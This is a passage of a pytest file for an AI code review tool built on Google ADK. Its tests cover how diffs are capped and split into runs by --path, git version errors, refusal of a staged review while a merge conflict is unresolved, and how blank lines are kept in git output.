        printed runs and asked whether to go on for a change it could read. The files the change keeps take the room
        first; a deleted one left out is named in the block and counted nowhere else."""
        from adk_review.collect import change, diff

        gone = "diff --git a/a_old.py b/a_old.py\ndeleted file mode 100644\n--- a/a_old.py\n+++ /dev/null\n"
        gone += "@@ -1,2 +0,0 @@\n-x = 1\n-y = 2\n"
        added = self._diff("b_new.py", "z = 3")
        entries = [{"path": "a_old.py", "status": "D"}, {"path": "b_new.py", "status": "A"}]
        room = max(len(diff.framed(path, text)[0]) for path, text in (("a_old.py", gone), ("b_new.py", added)))
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", room)  # room for one of the two
        files, block, _excluded, left_out, parts = change.shown_to_guidelines(entries, [gone, added], 2_000, ())
        assert [f["unread"] for f in files] == ["", ""] and "b_new.py" in block, block
        assert left_out == 0 and parts == [], (left_out, parts)
        assert "[… 1 more file(s) not shown: past" in block, "the deleted file is still named as not shown"

    def test_no_planned_run_reads_only_files_the_change_deleted(self, monkeypatch) -> None:
        """Read by review: the plan counted deleted files too, and planned runs that read nothing but them, each a
        review's calls for no hole. The runs read what the change keeps; a deleted file beside them goes last."""
        from adk_review.collect import change, diff

        def gone(path: str) -> str:
            head = f"diff --git a/{path} b/{path}\ndeleted file mode 100644\n--- a/{path}\n+++ /dev/null\n"
            return head + "@@ -1,3 +0,0 @@\n" + "".join(f"-x_{n} = {n}\n" for n in range(3))

        kept = {path: self._diff(path, *(f"y_{n} = {n}" for n in range(3))) for path in ("src/a.py", "src/b.py")}
        deleted = {path: gone(path) for path in ("gone/c.py", "gone/d.py")}
        entries = [{"path": p, "status": "A"} for p in kept] + [{"path": p, "status": "D"} for p in deleted]
        room = max(len(diff.framed(path, text)[0]) for path, text in {**kept, **deleted}.items())
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", room)  # room for one file a run
        _files, _block, _excluded, left_out, parts = change.shown_to_guidelines(
            entries, [*kept.values(), *deleted.values()], 2_000, ()
        )
        assert left_out == 1 and parts == [["src/a.py"], ["src/b.py"]], parts

    def test_a_file_past_the_block_names_the_folder_that_reviews_it_in_a_smaller_run(self, monkeypatch) -> None:
        """Read by review on a branch of 58 files: nine test files past the block were each named with "--path
        narrows a review", and the person had to find which folder. The branch's `tests` alone fit. Each file left out
        names the first folder under the review's own `--path` that holds it and not every file shown, so the run it
        names reads fewer files and never names itself again; where none does, or a shell would need the name quoted,
        the sentence names no folder."""
        from adk_review.collect import change, diff

        def why(paths: list[str], scope: tuple[str, ...] = ()) -> dict[str, str]:
            entries = [{"path": p, "status": "A"} for p in paths]
            diffs = [self._diff(p, "x = 1") for p in paths]
            # Room for the largest file alone: each fits a run of its own, and no two fit one.
            largest = max(len(diff.framed(p, d)[0]) for p, d in zip(paths, diffs, strict=True))
            monkeypatch.setattr(change, "BLOCK_CAP_CHARS", largest)
            files = change.shown_to_guidelines(entries, diffs, diff.DIFF_CAP_CHARS, [], scope=scope)[0]
            cap = f"past the {change.BLOCK_CAP_CHARS:,} characters the guidelines read in all. "
            return {f["path"]: f["unread"].removeprefix(cap) for f in files if f["unread"]}

        found = why(["src/a.py", "tests/unit/b.py"])
        assert found == {"tests/unit/b.py": "Review it in a smaller run with --path tests"}, found
        found = why(["tests/a/x.py", "tests/b/y.py"], scope=("tests",))
        assert found == {"tests/b/y.py": "Review it in a smaller run with --path tests/b"}, found
        # The planned run's own `--path`, which fits, a file where its folder does not: read by review, a folder
        # guessed from the paths alone, `--path src`, held both files and was past the block again.
        assert why(["src/a.py", "src/b.py"]) == {"src/b.py": "Review it in a smaller run with --path src/b.py"}
        assert why(["a.py", "b.py"]) == {"b.py": "Review it in a smaller run with --path b.py"}
        for paths in (["a/x.py", "my tests/b.py"], ["-a/x.py", "-cfg/b.py"]):  # quoting, or read as a flag
            (said,) = why(paths).values()
            assert said == "--path narrows a review", (paths, said)

    def test_a_change_too_large_for_one_run_is_planned_as_runs_that_each_fit(self) -> None:
        """Asked by the owner, after a branch of 58 files left nine unread: the review knows before any model call
        that the guidelines cannot read it all, so it plans the runs that can, each the `--path` values one run
        names. A folder goes whole where it fits, else its folders and files one level down; each, in path order,
        goes to the first run with room for it. A change that fits needs no plan."""
        from adk_review.collect.change import in_parts

        assert in_parts({"src/a.py": 100, "tests/b.py": 100}, (), 250) == [], "it fits: one run"
        assert in_parts({"src/a.py": 100, "tests/b.py": 200}, (), 250) == [["src"], ["tests"]]
        assert in_parts({"a/x.py": 50, "b/y.py": 50, "c/z.py": 200}, (), 250) == [["a", "b"], ["c"]]
        assert in_parts({"tests/a/x.py": 150, "tests/b/y.py": 150}, ("tests",), 250) == [["tests/a"], ["tests/b"]]
        assert in_parts({"a.py": 200, "src/b.py": 200}, (), 250) == [["a.py"], ["src"]], "a file at the top"
        sizes = {"src/one/a.py": 150, "src/one/b.py": 150, "src/two.py": 50}  # each costs 2 more, the line between
        planned = in_parts(sizes, (), 250)
        assert planned == [["src/one/a.py", "src/two.py"], ["src/one/b.py"]], planned
        assert sorted(path for run in planned for path in run) == sorted(sizes), "every file in one run alone"
        # Measured over a project's history: filling only the last run planned 83 runs where 69 held the same files.
        assert in_parts({"a.py": 150, "b.py": 200, "c.py": 90}, (), 250) == [["a.py", "c.py"], ["b.py"]], "not 3"

    def test_with_no_guideline_no_file_is_capped_or_shown_and_what_no_one_reads_is_still_named(self) -> None:
        """Measured: the view cost 2.3 s of a 10.5 s `default-rules` review of 2,683 files, the pre-push hook's
        profile, and nothing read it. The rules read every added line, so only what no one can read is named."""
        from adk_review.collect import change

        binary = "diff --git a/logo.png b/logo.png\nBinary files /dev/null and b/logo.png differ\n"
        entries = [{"path": p, "status": "A"} for p in ("a.py", "logo.png", "vendor.png")]
        diffs = [self._diff("a.py", "x" * 50), binary, binary]
        files, block, excluded, left_out, parts = change.shown_to_guidelines(
            entries, diffs, 10, ["vendor*"], shown=False
        )
        assert parts == [], "with no guideline, no run is planned"
        code, image, _vendor = files
        assert code["quotable"] == [] and not code["cut"] and code["unread"] == "", "past the cap, cut for no one"
        assert image["unread"].startswith("binary"), "what no one can read is still named"
        assert excluded == {"vendor.png": "vendor*"} and "### " not in block and left_out == 0, block
        assert [sorted(f["added_at"]) for f in files] == [[1], [], []], "every file's added lines, for the rules"


def test_the_intakes_tools_run_git_off_the_loop(demo_repo: Path) -> None:
    """ADK awaits an async tool but calls a sync one inline on the event loop unless a thread pool is configured,
    which `adk web` never does, so git ran on the one loop that serves every session: each tool is a coroutine, and
    its git runs in a thread."""
    import asyncio
    import inspect

    from adk_review.judge import tools as model_tools

    context = tool_context()
    assert inspect.iscoroutinefunction(model_tools.inspect_repository)
    assert inspect.iscoroutinefunction(model_tools.changed_files)
    assert asyncio.run(model_tools.inspect_repository(str(demo_repo), BASE, HEAD, context))["status"] == "success"
    assert asyncio.run(model_tools.changed_files(context))["count"] == 4


def test_a_git_older_than_2_41_is_named_with_the_install_to_make(monkeypatch, tmp_path: Path) -> None:
    """Read by an audit, and reproduced: git before 2.41 knows no `--attr-source`, which every diff of a review asks
    for, and a review, a commit and a push each stopped on `unknown option: --attr-source=...`, naming no next step.
    Debian 12 ships git 2.39. The error now says which git the review needs."""
    from adk_review.collect import git

    said = b"unknown option: --attr-source=4b825dc6\nusage: git [-v | --version] [-h | --help]\n"
    monkeypatch.setattr(git, "_run", lambda *_args, **_kwargs: subprocess.CompletedProcess([], 129, b"", said))
    with pytest.raises(git.GitError) as raised:
        git._git_raw(str(tmp_path), "--attr-source=4b825dc6", "diff-tree", "-p")
    assert str(raised.value) == "git diff-tree failed: this git is older than 2.41. Install git 2.41 or later"


def test_a_staged_review_of_an_index_holding_a_conflict_is_refused(tmp_path: Path) -> None:
    """Read by an audit, and reproduced: during a merge that stopped on a conflict, `--staged` approved, exit 0, its
    file listed as read, though the rules read one side's blob and none of the person's resolution. An index holding
    a conflict is now refused, with what to do."""
    from adk_review.collect.git import preflight_staged

    repo = _branch_off_empty(tmp_path / "repo", "ours")
    _committed(repo, "a.py", "x = 1\n", "ours")
    _git_in(repo, "checkout", "-q", "-b", "theirs", BASE)
    _committed(repo, "a.py", "x = 2\n", "theirs")
    _git_in(repo, "checkout", "-q", "ours")
    with pytest.raises(subprocess.CalledProcessError):
        _git_in(repo, "merge", "-q", "theirs")
    scope = preflight_staged(str(repo))
    assert scope == {
        "status": "error",
        "error_message": "the index holds a conflict in a.py. Resolve it, git add it, then review again",
    }


def test_read_only_keeps_an_answers_ends_where_asked(tmp_path: Path) -> None:
    """The front end reads a file's lines by their numbers, to end a comment's place at a line's end. Measured: the
    trimmed answer of `git show` lost a file's opening blank lines, and every line after them answered to a number two
    lower."""
    from adk_review.collect.git import read_only

    _git_in(tmp_path, "init", "-q", "-b", BASE)
    _committed(tmp_path, "a.py", "\n\nx = 1\n")
    assert read_only(str(tmp_path), "show", "HEAD:a.py")[1] == "x = 1", "trimmed, as every caller before read it"
    assert read_only(str(tmp_path), "show", "HEAD:a.py", strip=False)[1] == "\n\nx = 1\n"
